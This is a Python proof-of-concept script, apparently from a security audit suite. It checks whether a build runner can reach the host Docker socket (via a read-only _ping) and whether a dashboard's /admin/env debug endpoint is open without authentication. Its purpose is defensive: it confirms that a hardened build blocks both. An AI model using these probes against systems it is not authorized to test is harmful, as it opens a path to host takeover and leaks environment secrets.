"""PoC A05 (F-06): Security misconfiguration - Docker socket and open debug.

The runner mounts the host Docker socket "for nested builds", so code in the
runner can drive the host daemon; container escape becomes host control. The
dashboard also serves `/admin/env` without authentication. The hardened build
removes the mount and requires the lead role for the debug endpoint.
"""

from __future__ import annotations

import _poc

# Probe the host Docker daemon from inside the runner with a read-only _ping.
PROBE = r"""
import socket
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.settimeout(5)
s.connect("/var/run/docker.sock")
s.sendall(b"GET /_ping HTTP/1.0\r\nHost: localhost\r\n\r\n")
print(s.recv(256).decode(errors="replace").splitlines()[0])
"""


def main() -> None:
    _poc.banner("A05: reach the host Docker daemon from inside the runner")
    probe = _poc.in_runner(PROBE)
    socket_line = probe.stdout.strip() or probe.stderr.strip().splitlines()[-1:]
    print(f"runner -> docker.sock: {socket_line}")
    socket_reachable = "200" in probe.stdout

    _poc.banner("A05: read the unauthenticated debug endpoint")
    status, body = _poc.call("GET", f"{_poc.DASHBOARD}/admin/env")
    debug_open = status == 200
    print(f"/admin/env (no auth) -> HTTP {status}")

    if socket_reachable and debug_open:
        _poc.succeed("host Docker socket reachable and debug endpoint open")
    reason = []
    if not socket_reachable:
        reason.append("Docker socket not reachable")
    if not debug_open:
        reason.append(f"/admin/env requires auth (HTTP {status})")
    _poc.blocked("; ".join(reason))


if __name__ == "__main__":
    main()
